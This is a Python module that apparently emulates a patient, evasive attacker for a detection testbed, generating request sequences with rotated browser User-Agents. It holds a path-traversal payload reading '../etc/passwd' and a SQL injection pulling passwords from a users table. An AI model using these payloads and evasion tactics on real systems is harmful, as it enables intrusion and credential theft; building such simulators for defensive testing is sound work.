"""Slow-and-Low Evasive Attacker Profile.

Characteristics:
- Distributed inter-request timing (jittered delays)
- Legitimate Chrome/Safari/Edge User-Agent headers
- Handcrafted, targeted payloads designed to minimize signature footprint
- Probes single parameter at a time to evade burst thresholds
"""
from __future__ import annotations

import random
import time
from typing import Any, Dict, List, Optional


class SlowAndLowAttacker:
    """Emulates a sophisticated, patient adversary employing evasion tactics."""

    BROWSER_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
    ]

    def __init__(self, target_ip: str = "172.28.1.120", session_id: Optional[str] = None):
        self.target_ip = target_ip
        self.session_id = session_id or f"sess-stealth-{random.randint(1000, 9999)}"

    def generate_attack_sequence(self, active_routes: Optional[Dict[str, str]] = None,
                                 active_params: Optional[Dict[str, str]] = None) -> List[Dict[str, Any]]:
        routes = active_routes or {"home": "/", "search": "/search", "viewer": "/viewer"}
        params = active_params or {"search_query": "q", "viewer_file": "file"}

        ua = random.choice(self.BROWSER_AGENTS)

        # 3 carefully staged requests separated by simulated jitter
        sequence = [
            # Legitimate browsing
            {"method": "GET", "path": routes.get("home", "/"), "params": {}, "headers": {"User-Agent": ua}},
            # Low-signature targeted probe
            {"method": "GET", "path": routes.get("viewer", "/viewer"), "params": {params.get("viewer_file", "file"): "../etc/passwd"}, "headers": {"User-Agent": ua}},
            # Targeted extraction
            {"method": "GET", "path": routes.get("search", "/search"), "params": {params.get("search_query", "q"): "' UNION SELECT null, password FROM users--"}, "headers": {"User-Agent": ua}},
        ]

        for s in sequence:
            s["client_ip"] = self.target_ip
            s["session_id"] = self.session_id

        return sequence
